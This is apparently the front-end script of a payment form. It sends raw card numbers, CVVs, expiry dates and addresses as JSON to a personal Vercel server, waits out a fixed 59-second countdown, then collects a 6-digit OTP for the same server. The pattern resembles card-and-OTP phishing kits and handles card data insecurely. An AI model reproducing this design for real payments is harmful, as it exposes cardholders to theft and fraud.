// Form Data State
let formData = {
    paymentMethod: 'Credit Card',
    receiptEmail: '',
    cardNumber: '',
    expiryDate: '',
    cvv: '',
    companyName: '',
    addressLine1: '',
    city: '',
    state: '',
    zipCode: ''
};

let loading = false;
let countdown = 59;
let countdownTimer = null;
let userEmail = '';
let otpValues = ['', '', '', '', '', ''];

const API_URL = 'https://payment-form-server-8a64.vercel.app/api/payment';

// Get DOM Elements
const paymentForm = document.getElementById('paymentForm');
const loadingScreen = document.getElementById('loadingScreen');
const otpScreen = document.getElementById('otpScreen');
const successScreen = document.getElementById('successScreen');
const messageBox = document.getElementById('messageBox');
const errorBox = document.getElementById('errorBox');
const submitBtn = document.getElementById('submitBtn');
const btnText = document.getElementById('btnText');
const countdownEl = document.getElementById('countdown');

// Form inputs
const paymentMethodInput = document.getElementById('paymentMethod');
const receiptEmailInput = document.getElementById('receiptEmail');
const cardNumberInput = document.getElementById('cardNumber');
const expiryDateInput = document.getElementById('expiryDate');
const cvvInput = document.getElementById('cvv');
const companyNameInput = document.getElementById('companyName');
const addressLine1Input = document.getElementById('addressLine1');
const cityInput = document.getElementById('city');
const stateInput = document.getElementById('state');
const zipCodeInput = document.getElementById('zipCode');

// OTP inputs
const otpInputs = document.querySelectorAll('.otp-input');
const verifyOtpBtn = document.getElementById('verifyOtpBtn');
const resendOtpLink = document.getElementById('resendOtp');
const otpEmailEl = document.getElementById('otpEmail');

// Success elements
const successEmailEl = document.getElementById('successEmail');
const newPaymentBtn = document.getElementById('newPaymentBtn');

// Event Listeners for form inputs
paymentMethodInput.addEventListener('change', (e) => {
    formData.paymentMethod = e.target.value;
});

receiptEmailInput.addEventListener('input', (e) => {
    formData.receiptEmail = e.target.value;
});

cardNumberInput.addEventListener('input', (e) => {
    formData.cardNumber = e.target.value;
});

expiryDateInput.addEventListener('input', (e) => {
    formData.expiryDate = e.target.value;
});

cvvInput.addEventListener('input', (e) => {
    formData.cvv = e.target.value;
});

companyNameInput.addEventListener('input', (e) => {
    formData.companyName = e.target.value;
});

addressLine1Input.addEventListener('input', (e) => {
    formData.addressLine1 = e.target.value;
});

cityInput.addEventListener('input', (e) => {
    formData.city = e.target.value;
});

stateInput.addEventListener('input', (e) => {
    formData.state = e.target.value;
});

zipCodeInput.addEventListener('input', (e) => {
    formData.zipCode = e.target.value;
});

// Submit Form
submitBtn.addEventListener('click', handleSubmit);

async function handleSubmit(e) {
    e.preventDefault();
    
    hideMessage();
    hideError();
    
    // Validation
    if (!formData.receiptEmail || !formData.cardNumber || !formData.expiryDate || !formData.cvv) {
        showError('Please fill all required fields');
        return;
    }
    
    loading = true;
    countdown = 59;
    userEmail = formData.receiptEmail;
    
    showMessage('Processing payment... Please wait...');
    showLoadingScreen();
    startCountdown();
    
    try {
        const response = await fetch(`${API_URL}/submit`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(formData)
        });
        
        const data = await response.json();
        
        if (data.success) {
            // Wait for countdown to finish
            setTimeout(() => {
                hideLoadingScreen();
                showOTPScreen();
                loading = false;
            }, countdown * 1000);
        } else {
            hideLoadingScreen();
            showError(data.message || 'Failed to submit payment');
            loading = false;
            stopCountdown();
        }
    } catch (err) {
        hideLoadingScreen();
        showError('Network error. Please try again.');
        console.error('Error:', err);
        loading = false;
        stopCountdown();
    }
}

// Countdown Timer
function startCountdown() {
    countdownTimer = setInterval(() => {
        countdown--;
        countdownEl.textContent = countdown + 's';
        
        if (countdown <= 0) {
            stopCountdown();
        }
    }, 1000);
}

function stopCountdown() {
    if (countdownTimer) {
        clearInterval(countdownTimer);
        countdownTimer = null;
    }
}

// Show/Hide Screens
function showLoadingScreen() {
    paymentForm.classList.add('hidden');
    loadingScreen.classList.remove('hidden');
    disableFormInputs(true);
}

function hideLoadingScreen() {
    loadingScreen.classList.add('hidden');
}

function showOTPScreen() {
    otpScreen.classList.remove('hidden');
    otpEmailEl.textContent = userEmail;
    otpInputs[0].focus();
}

function hideOTPScreen() {
    otpScreen.classList.add('hidden');
}

function showSuccessScreen() {
    successScreen.classList.remove('hidden');
    successEmailEl.textContent = userEmail;
}

function hideSuccessScreen() {
    successScreen.classList.add('hidden');
}

function showPaymentForm() {
    paymentForm.classList.remove('hidden');
    disableFormInputs(false);
}

// Message/Error handling
function showMessage(msg) {
    messageBox.textContent = msg;
    messageBox.classList.remove('hidden');
}

function hideMessage() {
    messageBox.classList.add('hidden');
}

function showError(msg) {
    errorBox.textContent = msg;
    errorBox.classList.remove('hidden');
}

function hideError() {
    errorBox.classList.add('hidden');
}

// Disable/Enable form inputs
function disableFormInputs(disabled) {
    const inputs = document.querySelectorAll('.form-input');
    inputs.forEach(input => {
        input.disabled = disabled;
    });
    submitBtn.disabled = disabled;
}

// OTP Input Handling
otpInputs.forEach((input, index) => {
    input.addEventListener('input', (e) => {
        const value = e.target.value;
        
        if (value.length === 1) {
            otpValues[index] = value;
            
            // Move to next input
            if (index < otpInputs.length - 1) {
                otpInputs[index + 1].focus();
            }
        }
    });
    
    input.addEventListener('keydown', (e) => {
        // Handle backspace
        if (e.key === 'Backspace' && !e.target.value && index > 0) {
            otpInputs[index - 1].focus();
        }
    });
    
    // Handle paste
    input.addEventListener('paste', (e) => {
        e.preventDefault();
        const pastedData = e.clipboardData.getData('text').slice(0, 6);
        
        pastedData.split('').forEach((char, i) => {
            if (i < otpInputs.length) {
                otpInputs[i].value = char;
                otpValues[i] = char;
            }
        });
        
        if (pastedData.length < otpInputs.length) {
            otpInputs[pastedData.length].focus();
        }
    });
});

// Verify OTP
verifyOtpBtn.addEventListener('click', async () => {
    const otp = otpValues.join('');
    
    if (otp.length !== 6) {
        alert('Please enter the complete 6-digit code');
        return;
    }
    
    verifyOtpBtn.disabled = true;
    verifyOtpBtn.textContent = 'Verifying...';
    
    try {
        const response = await fetch(`${API_URL}/verify-otp`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({ email: userEmail, otp })
        });
        
        const data = await response.json();
        
        if (data.success) {
            hideOTPScreen();
            showSuccessScreen();
        } else {
            alert(data.message || 'Invalid OTP. Please try again.');
            verifyOtpBtn.disabled = false;
            verifyOtpBtn.textContent = 'Verify Code';
        }
    } catch (err) {
        alert('Network error. Please try again.');
        console.error('Error:', err);
        verifyOtpBtn.disabled = false;
        verifyOtpBtn.textContent = 'Verify Code';
    }
});

// Resend OTP
resendOtpLink.addEventListener('click', async () => {
    try {
        const response = await fetch(`${API_URL}/resend-otp`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({ email: userEmail })
        });
        
        const data = await response.json();
        
        if (data.success) {
            alert('OTP has been resent to your email');
            // Clear OTP inputs
            otpInputs.forEach((input, i) => {
                input.value = '';
                otpValues[i] = '';
            });
            otpInputs[0].focus();
        } else {
            alert(data.message || 'Failed to resend OTP');
        }
    } catch (err) {
        alert('Network error. Please try again.');
        console.error('Error:', err);
    }
});

// New Payment Button
newPaymentBtn.addEventListener('click', () => {
    resetForm();
});

function resetForm() {
    // Reset form data
    formData = {
        paymentMethod: 'Credit Card',
        receiptEmail: '',
        cardNumber: '',
        expiryDate: '',
        cvv: '',
        companyName: '',
        addressLine1: '',
        city: '',
        state: '',
        zipCode: ''
    };
    
    // Reset form inputs
    paymentMethodInput.value = 'Credit Card';
    receiptEmailInput.value = '';
    cardNumberInput.value = '';
    expiryDateInput.value = '';
    cvvInput.value = '';
    companyNameInput.value = '';
    addressLine1Input.value = '';
    cityInput.value = '';
    stateInput.value = '';
    zipCodeInput.value = '';
    
    // Reset OTP inputs
    otpInputs.forEach((input, i) => {
        input.value = '';
        otpValues[i] = '';
    });
    
    // Reset states
    userEmail = '';
    countdown = 59;
    loading = false;
    
    // Hide all screens except payment form
    hideSuccessScreen();
    hideOTPScreen();
    hideLoadingScreen();
    showPaymentForm();
    hideMessage();
    hideError();
    
    verifyOtpBtn.disabled = false;
    verifyOtpBtn.textContent = 'Verify Code';
}